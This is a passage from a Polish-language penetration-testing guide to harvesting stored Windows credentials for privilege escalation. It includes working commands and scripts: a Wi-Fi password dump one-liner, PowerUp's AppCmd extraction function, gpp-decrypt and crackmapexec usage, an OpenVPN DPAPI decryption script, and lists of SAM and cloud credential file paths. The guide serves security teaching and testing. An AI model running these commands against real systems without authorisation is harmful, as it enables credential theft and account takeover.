Za pomocą modułu `sekurlsa::dpapi` możesz **wyodrębnić wiele kluczy** **głównych DPAPI** z **pamięci** (jeśli masz uprawnienia roota).


{{#ref}}
dpapi-extracting-passwords.md
{{#endref}}

### <span class="translation-source-anchor" id="powershell-credentials"></span>Poświadczenia PowerShell

**Poświadczenia PowerShell** są często używane do **skryptów** i zadań automatyzacji jako wygodny sposób przechowywania zaszyfrowanych danych uwierzytelniających. Są chronione za pomocą **DPAPI**, co zazwyczaj oznacza, że można je odszyfrować tylko na tym samym komputerze i przez tego samego użytkownika, który je utworzył.

Wyeksportowane poświadczenie może mieć dowolną nazwę pliku lub ścieżkę z rozszerzeniem `.xml`. Gdy skrypt lub inwentaryzacja plików wskazuje taki plik, ustal rzeczywisty katalog profilu konta zamiast zakładać, że jest to `C:\Users`: [system Windows może umieścić profile w innym miejscu](https://learn.microsoft.com/en-us/windows/win32/shell/profiles-directory). Czytelny plik to jedynie wskazówka; [funkcja Windows `Export-Clixml` wiąże zaszyfrowane poświadczenie z użytkownikiem i komputerem, na których zostało wyeksportowane](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-clixml), a każde odzyskane konto musi mieć osobno odpowiednie uprawnienia do docelowej usługi. Najpierw sprawdź ścieżki i listy ACL, nie wyświetlając podczas rutynowego przeglądu zaszyfrowanych ani jawnych wartości.

Aby **odszyfrować** poświadczenia PS z pliku, który je zawiera, możesz wykonać:

```bash
PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Zapisane połączenia RDP

Można je znaleźć w `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
oraz w `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="recently-run-commands"></span>Ostatnio uruchamiane polecenia

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Menedżer poświadczeń Pulpitu zdalnego**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Użyj modułu `dpapi::rdg` **Mimikatz** z odpowiednim `/masterkey`, aby **odszyfrować dowolne pliki .rdg**\
Za pomocą modułu `sekurlsa::dpapi` Mimikatz można **wyodrębnić z pamięci wiele kluczy głównych DPAPI** .

**mRemoteNG używa innego magazynu połączeń.** Sprawdź czytelne pliki XML w lokalizacji `%APPDATA%\mRemoteNG` oraz w folderze Dokumenty użytkownika, w tym pliki o zwykłych nazwach, takich jak `config.xml`. Przed uznaniem pliku XML za źródło danych uwierzytelniających zidentyfikuj schemat połączeń i zaszyfrowane atrybuty `Password`. Zapisana wartość nie jest hasłem DPAPI/RDCMan; możliwość jej odzyskania zależy od ustawień szyfrowania pliku oraz od tego, czy użyto niestandardowego hasła głównego. Podczas szerokiego wyszukiwania nie wyświetlaj zaszyfrowanych wartości.

**Eksporty profili Remote Desktop Plus** mogą być również czytelne w katalogach użytkowników lub we współdzielonym folderze administracyjnym. Eksport starszego typu `profiles.xml` zawiera wpisy `Data/Profile` z elementami `ProfileName`, `Password` i `Secure`. Niepusty element hasła traktuj jako potencjalne źródło danych uwierzytelniających, ale go nie wyświetlaj ani nie zakładaj, że zawiera tekst jawny: [według informacji producenta](https://www.donkz.nl/) ochrona profilu może być powiązana z kontem i komputerem, na którym go utworzono, albo skonfigurowana mniej restrykcyjnie. Zanim na nim polegniesz, potwierdź pochodzenie pliku i warunki odzyskania danych.

### <span class="translation-source-anchor" id="sticky-notes"></span>Notatki samoprzylepne

Użytkownicy często używają aplikacji Sticky Notes na stacjach roboczych z systemem Windows do **zapisywania haseł** i innych informacji, nie zdając sobie sprawy, że są one przechowywane w pliku bazy danych. Plik ten znajduje się w lokalizacji `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` i zawsze warto go wyszukać oraz sprawdzić.

Użytkownicy czasami zapisują hasła i inne informacje w aplikacjach z karteczkami samoprzylepnymi. Aplikacja Sticky Notes ze sklepu Microsoft zazwyczaj przechowuje notatki w lokalizacji `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; starsze lub inne aplikacje mogą używać innych magazynów w profilu użytkownika, w tym LevelDB. Zanim uznasz brak pliku SQLite za brak notatek, ustal, jaka aplikacja jest zainstalowana i jakiego formatu pamięci używa.

Jeśli Sticky Notes używa dziennika zapisu z wyprzedzeniem SQLite (WAL), sama kopia pliku `plum.sqlite` może nie zawierać ostatnio zatwierdzonych notatek. Zachowaj odpowiadający mu plik `plum.sqlite-wal` wraz ze spójną kopią bazy danych i dołącz plik `plum.sqlite-shm`, jeśli jest dostępny; indeks pamięci współdzielonej można odtworzyć, ale plik WAL jest częścią trwałego stanu bazy danych. Zobacz [dokumentację SQLite dotyczącą WAL](https://www.sqlite.org/wal.html). Notatka zawierająca nazwę konta lub hasło jest jedynie wskazówką dotyczącą danych uwierzytelniających: osobno zweryfikuj konto, dozwolony dostęp i ponowne użycie hasła. Zaszyfrowany wpis menedżera haseł wymaga dodatkowo rzeczywistego klucza deszyfrującego i interpretacji właściwej dla aplikacji, zanim będzie można na jego podstawie potwierdzić logowanie z wyższymi uprawnieniami.

### AppCmd.exe

**Pamiętaj, że aby odzyskać hasła z AppCmd.exe, musisz mieć uprawnienia administratora i uruchomić program na poziomie wysokiej integralności.**\
**AppCmd.exe** znajduje się w katalogu `%systemroot%\system32\inetsrv\`.\
Jeśli ten plik istnieje, możliwe, że skonfigurowano pewne **dane uwierzytelniające** , które można **odzyskać**.

Ten kod został zaczerpnięty z [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Sprawdź, czy istnieje `C:\Windows\CCM\SCClient.exe`.\
Instalatory są **uruchamiane z uprawnieniami SYSTEM**, a wiele z nich jest podatnych na **ładowanie boczne bibliotek DLL (informacje z** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)).

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="files-and-registry-credentials"></span>Pliki i rejestr (dane uwierzytelniające)

### <span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Ślady danych uwierzytelniających narzędzi pomocy technicznej w rejestrze

Niektóre starsze instalacje oprogramowania do zdalnej pomocy technicznej zachowują nazwy wartości związane z hasłami w ustalonych kluczach rejestru aplikacji. Na przykład wartość `SecurityPasswordAES` w TeamViewer wskazywała na skonfigurowane statyczne hasło sesji w wersjach wcześniejszych niż 9, zgodnie z [wyjaśnieniem dostawcy dotyczącym klucza rejestru](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988). Znacznik w nazwie wartości jest jedynie wskazówką do dalszej weryfikacji: przed oceną tych danych uwierzytelniających sprawdź zainstalowaną wersję, możliwość odczytu danych wartości, ich format oraz bieżący sposób uwierzytelniania. Przejście od hasła do zdalnej pomocy technicznej do konta Windows o wyższych uprawnieniach wymaga również potwierdzenia faktycznego ponownego użycia hasła oraz upoważnienia do korzystania z tego konta. Nie umieszczaj tekstu zaszyfrowanych danych ani odzyskanych haseł w standardowych wynikach inwentaryzacji.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Współdzielone arkusze kalkulacyjne z chronionymi arkuszami

Jeśli istnieje podejrzenie, że czytelny współdzielony skoroszyt zawiera dane kont, odróżnij **szyfrowanie pliku** od ochrony arkusza lub ukrytych kolumn. [Microsoft informuje](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel), że ochrona arkusza kontroluje edycję i nie jest funkcją zabezpieczeń; sama w sobie nie potwierdza, że zawartość skoroszytu jest zaszyfrowana. Przeglądaj wyłącznie pliki, do których masz upoważnienie i które są istotne, a podczas szeroko zakrojonej inwentaryzacji unikaj wyświetlania potencjalnych sekretów. Sama czytelna ścieżka `.xlsx`, chroniony arkusz lub ukryta kolumna nie dowodzą, że istnieją dane uwierzytelniające ani że którekolwiek konto ma wyższe uprawnienia; osobno zweryfikuj rzeczywiste dane i bieżące uprawnienia konta.

### <span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Zmiany zachowane przez serwer CI

Serwer CI może zachowywać przesłane zmiany w kodzie źródłowym w swoim katalogu danych nawet po zakończeniu kompilacji. [Dokumentacja TeamCity wskazuje](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html), że `system/changes` służy do przechowywania zmian z uruchomień zdalnych; katalog danych można skonfigurować i nie musi on znajdować się w `ProgramData`. Czytelna łatka może zachować usunięte lub dodane odwołania do pliku poświadczeń, klucza szyfrowania albo skryptu, który korzysta z obu. Na przykład przepływ pracy PowerShell `ConvertTo-SecureString -Key` wymaga zarówno klucza AES, jak i zaszyfrowanego ciągu; [Microsoft dokumentuje](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring), że klucz jest przekazywany osobno. Najpierw sprawdź wyłącznie dostępne nazwy łatek, a następnie, działając z odpowiednimi uprawnieniami, przejrzyj istotną zawartość, nie wyświetlając sekretów w wynikach rutynowej enumeracji. Sama ścieżka do łatki, zaszyfrowana wartość ani odwołanie do klucza nie dowodzą, że poświadczenie jest prawidłowe ani że dostępne są wyższe uprawnienia. Ogranicz uprawnienia ACL katalogów danych i unikaj umieszczania sekretów w zatwierdzanych zmianach kompilacji.

### <span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Niestandardowa rotacja haseł lokalnego administratora

Autorski mechanizm rotacji haseł może przechowywać zaszyfrowane hasło lokalnego administratora w lokalnej usłudze, a poświadczenia magazynu danych umieszczać w czytelnym pliku `.env` lub obok pliku binarnego aktualizatora. Oceń łącznie zaplanowane zadanie aktualizatora, konto, uprawnienia ACL konfiguracji, odbiornik i uprawnienia do magazynu danych. Do magazynu danych nasłuchującego wyłącznie na interfejsie loopback nadal ma dostęp lokalny użytkownik dysponujący prawidłowymi poświadczeniami, ale samo uwierzytelnienie nie dowodzi, że może odczytywać odpowiednie rekordy. Jeśli ziarno szyfrowania lub materiał klucza jest dostępny obok szyfrogramu, przed zaufaniem szyfrowaniu sprawdź dokładny sposób wyprowadzania klucza. Schemat deterministycznie wyprowadzający klucz AES z ujawnionego ziarna za pomocą Go [`math/rand`](https://pkg.go.dev/math/rand) nie nadaje się do ochrony tego hasła; dokumentacja Go wskazuje, że ten pakiet nie jest odpowiedni do zastosowań wymagających losowości istotnej z punktu widzenia bezpieczeństwa. Zanim uznasz odzyskane hasło za możliwą ścieżkę eskalacji uprawnień, potwierdź, że jest aktualne i należy do konta należącego do lokalnej grupy Administratorzy. Samo zaplanowane zadanie, ścieżka do pliku `.env` ani zaszyfrowany blok danych nie potwierdzają żadnego z tych warunków. Nie umieszczaj haseł ani materiału klucza w wynikach rutynowej enumeracji.

Do zarządzania hasłami lokalnych administratorów używaj [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview). Zasady przechowywania i kontroli dostępu w katalogu lub magazynie opartym na Entra różnią się od tych w niestandardowym lokalnym magazynie danych; Podobnie [role Elasticsearch](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) określają, czy uwierzytelniony użytkownik magazynu danych może odczytać konkretny indeks.

### <span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Archiwa wtyczek serwera Java a ponowne używanie poświadczeń

Niektóre wtyczki serwera Java są rozpowszechniane jako archiwa JAR w katalogu `plugins` serwera. Czytelna niestandardowa wtyczka może zawierać konfigurację lub kod bajtowy z osadzonym poświadczeniem usługi. Archiwum przeglądaj wyłącznie za odpowiednim upoważnieniem, a odzyskane sekrety pomijaj w wynikach rutynowej enumeracji. Sama ścieżka do wtyczki nie dowodzi, że istnieje w niej sekret, a odzyskane hasło usługi prowadzi do wyższych uprawnień tylko wtedy, gdy jest również prawidłowe dla konta o większych uprawnieniach. Sprawdź odpowiednie uprawnienia ACL plików i zastąp ponownie używane poświadczenia odrębnymi sekretami. Zobacz [przewodnik PaperMC dotyczący instalacji wtyczek](https://docs.papermc.io/paper/adding-plugins/), aby poznać układ katalogów, oraz [dokumentację Oracle dotyczącą plików JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html), aby dowiedzieć się więcej o zawartości archiwum.

### <span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Dane logowania do wbudowanej bazy danych Openfire

Instalacja Openfire korzystająca z wbudowanej bazy danych może przechowywać plik `openfire.script` w katalogu `Openfire\embedded-db`. Jeśli bieżące konto może go odczytać, sprawdź razem rekordy `OFUSER` i właściwość `passwordKey`. Zgodnie z [dokumentacją dostawcy użytkowników Openfire](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) hasła mogą być przechowywane w postaci jawnego tekstu lub szyfrowane za pomocą klucza przechowywanego we właściwości. Odzyskane hasło ma znaczenie dla eskalacji uprawnień tylko wtedy, gdy nadal jest ważne dla tożsamości o wyższych uprawnieniach; sama nazwa pliku nie dowodzi ani możliwości odczytu, ani ponownego użycia danych uwierzytelniających. Ścieżka jest wskazówką inwentaryzacyjną, dlatego nie umieszczaj zawartości bazy danych ani danych uwierzytelniających w rutynowych wynikach enumeracji.

Oddzielny plik `Openfire\conf\openfire.xml` może ujawnić skonfigurowane porty konsoli administracyjnej i interfejs powiązania, nawet gdy używana jest zewnętrzna baza danych. Openfire zwykle wiąże konsolę administracyjną z interfejsem loopback; lokalne konto nadal może uzyskać dostęp do tego adresu, jeśli nasłuchująca usługa działa. Sprawdź łącznie faktycznie nasłuchujący proces, autoryzowaną rolę administratora, zasady przesyłania wtyczek i tożsamość usługi Openfire. Administrator, który może zainstalować wtyczkę, może doprowadzić do uruchomienia jej kodu w kontekście usługi; może to oznaczać bardzo wysokie uprawnienia, jeśli usługa działa jako LocalSystem. Samo zgodne hasło konta lub możliwa do odczytania ścieżka konfiguracji nie dowodzą dostępu do konsoli administracyjnej ani możliwości wykonywania kodu. Zobacz [przewodnik dostawcy dotyczący instalacji i zarządzania wtyczkami](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) oraz [właściwość API przesyłania wtyczek](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Konfiguracja serwera zarządzającego na potrzeby analizy kryminalistycznej

Konfiguracje serwera Velociraptor, często nazwane `server.config.yaml`, mogą zawierać `CA.private_key` wewnętrznego urzędu certyfikacji. Jeśli użytkownik o niższych uprawnieniach może odczytać ten klucz, może być w stanie wygenerować certyfikat klienta API. To, czy prowadzi to do wyższych uprawnień, zależy od ról użytkowników na serwerze, dostępności API oraz tożsamości, z którą działa serwer lub agent docelowy. Konfiguracja klienta zawiera inne dane; jej znalezienie nie dowodzi dostępu do urzędu certyfikacji serwera. W niektórych wdrożeniach klucz prywatny urzędu certyfikacji jest przechowywany w trybie offline, więc w czytelnej konfiguracji serwera może go nie być.

Na serwerze Windows sprawdź listę kontroli dostępu (ACL) konfiguracji **serwera** w jego katalogu instalacyjnym oraz wszelkich chronionych kopii zapasowych. Jedną z możliwych lokalizacji jest `%ProgramFiles%\VelociraptorServer\server.config.yaml`; jeśli ścieżka skonfigurowana dla usługi jest inna, użyj jej. Potwierdź, że bieżąca tożsamość może odczytać plik i że rzeczywiście znajduje się w nim `CA.private_key`. Nie wyświetlaj klucza prywatnego w dziennikach ani wynikach enumeracji. Procedura dostawcy `config api_client` wykorzystuje klucz CA do wystawienia certyfikatu klienta, ale potrzebna jest również odpowiednia rola po stronie serwera; jej utworzenie lub zmiana może wymagać dostępu do zapisu w magazynie danych albo ponownego uruchomienia. Istniejąca uprzywilejowana tożsamość serwera może zapewnić dostęp nawet wtedy, gdy zapis jest niedostępny. Zapytania API z uprawnieniami do wykonywania poleceń są uruchamiane w kontekście odpowiedniego serwera lub agenta, który może mieć wysokie uprawnienia.

Chroń konfigurację serwera i kopie zapasowe za pomocą restrykcyjnych list kontroli dostępu (ACL), w miarę możliwości przechowuj klucz podpisujący CA w trybie offline oraz ogranicz role API i dostęp do nasłuchujących usług. Zobacz [dokumentację API Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) i [wskazówki dotyczące konfiguracji zabezpieczeń](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Dane logowania PuTTY

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY to osobny menedżer sesji. Jego natywny, zaszyfrowany magazyn może znajdować się w lokalizacji `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, natomiast wyeksportowana kopia zapasowa sesji może mieć nazwę `sessions-backup.dat` i być zapisana gdzie indziej. [Przewodnik eksportu SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) informuje, że eksporty są szyfrowane hasłem i mogą zawierać sesje, klucze, skrypty, tagi oraz powiązania; natywny magazyn wskazuje [forum pomocy technicznej](https://thwack.solarwinds.com/discussion/4520/saved-session-lost). Najpierw sprawdź uprawnienia do plików i ścieżki. Odnalezienie któregoś z tych plików nie ujawnia jego hasła ani nie dowodzi, że zapisane dane uwierzytelniające nadal są ważne lub zapewniają wyższe uprawnienia.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Klucze hostów SSH PuTTY

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Klucze SSH w rejestrze

Klucze prywatne SSH mogą być przechowywane w kluczu rejestru `HKCU\Software\OpenSSH\Agent\Keys`, dlatego warto sprawdzić, czy znajduje się tam coś interesującego:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Jeśli znajdziesz w tej ścieżce jakiś wpis, prawdopodobnie będzie to zapisany klucz SSH. Jest on przechowywany w postaci zaszyfrowanej, ale można go łatwo odszyfrować za pomocą [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Więcej informacji o tej technice: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Jeśli usługa `ssh-agent` nie jest uruchomiona i chcesz, aby uruchamiała się automatycznie podczas rozruchu, wykonaj:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Wygląda na to, że ta technika już nie działa. Utworzyłem kilka kluczy SSH, dodałem je za pomocą `ssh-add` i zalogowałem się przez SSH na komputer. Rejestr HKCU\Software\OpenSSH\Agent\Keys nie istnieje, a Procmon nie wykrył użycia `dpapi.dll` podczas uwierzytelniania kluczem asymetrycznym.

### <span class="translation-source-anchor" id="unattended-files"></span>Pliki instalacji nienadzorowanej

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Możesz również wyszukiwać te pliki za pomocą **Metasploit**: _post/windows/gather/enum_unattend_

Przykładowa zawartość:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Kopie zapasowe SAM i SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Czytelne pliki kopii zapasowych obrazu systemu Windows (`.wim`) mogą również zawierać offline’owe gałęzie rejestru `SAM`, `SECURITY` i `SYSTEM`. W pierwszej kolejności sprawdź lokalnie dostępne katalogi kopii zapasowych lub obrazów i obejrzyj **nazwy elementów** obrazu przed wypakowaniem czegokolwiek; sama nazwa pliku `.wim` nie dowodzi, że zawiera on dostępne gałęzie rejestru, a typowe obrazy `install.wim`, `boot.wim` i obrazy odzyskiwania często prowadzą na fałszywy trop. Udział SMB to osobna ścieżka dostępu i należy go sprawdzać tylko wtedy, gdy ten udział jest objęty zakresem. Zobacz [wskazówki Microsoftu dotyczące obrazów systemu Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) i [informacje o plikach gałęzi rejestru](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Dane logowania w chmurze

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>Lista witryn McAfee.xml

Wyszukaj plik o nazwie **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Hasło GPP zapisane w pamięci podręcznej

Wcześniej dostępna była funkcja umożliwiająca wdrażanie niestandardowych lokalnych kont administratora na grupie komputerów za pomocą Preferencji zasad grupy (GPP). Metoda ta miała jednak poważne luki w zabezpieczeniach. Po pierwsze, obiekty zasad grupy (GPO), przechowywane jako pliki XML w SYSVOL, były dostępne dla każdego użytkownika domeny. Po drugie, hasła w tych obiektach GPP, zaszyfrowane algorytmem AES256 przy użyciu publicznie udokumentowanego klucza domyślnego, mogły zostać odszyfrowane przez każdego uwierzytelnionego użytkownika. Stanowiło to poważne zagrożenie, ponieważ mogło umożliwić użytkownikom uzyskanie podwyższonych uprawnień.

Aby ograniczyć to ryzyko, opracowano funkcję wyszukującą lokalnie buforowane pliki GPP zawierające niepuste pole „cpassword”. Po znalezieniu takiego pliku funkcja odszyfrowuje hasło i zwraca niestandardowy obiekt PowerShell. Obiekt ten zawiera szczegółowe informacje o GPP i lokalizacji pliku, co ułatwia identyfikację i usunięcie tej luki w zabezpieczeniach.

Wyszukaj te pliki w `C:\ProgramData\Microsoft\Group Policy\history` lub w _**C:\Documents i Settings\All Users\Application Data\Microsoft\Group Policy\history** (przed wersją Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Aby odszyfrować cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Użycie crackmapexec do uzyskania haseł:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Konfiguracja witryny IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Przykład pliku web.config zawierającego dane logowania:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Archiwa kopii zapasowych w katalogu głównym witryny IIS

Stara kopia zapasowa ZIP umieszczona bezpośrednio w katalogu głównym serwisu może ujawniać wcześniejsze pliki konfiguracyjne i dane logowania nadające się do ponownego wykorzystania. Przed uznaniem tego za ujawnienie sprawdź skonfigurowaną ścieżkę fizyczną witryny oraz to, czy archiwum jest rzeczywiście dostępne przez HTTP. Domyślna ścieżka `C:\inetpub\wwwroot` to tylko potencjalna lokalizacja. Szybka lokalna inwentaryzacja może wyświetlić nazwy i rozmiary plików bez otwierania archiwów:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Nazwa archiwum nie dowodzi, że zawiera ono sekret ani że odzyskane dane logowania zapewniają wyższe uprawnienia.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Dane logowania OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Dzienniki

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
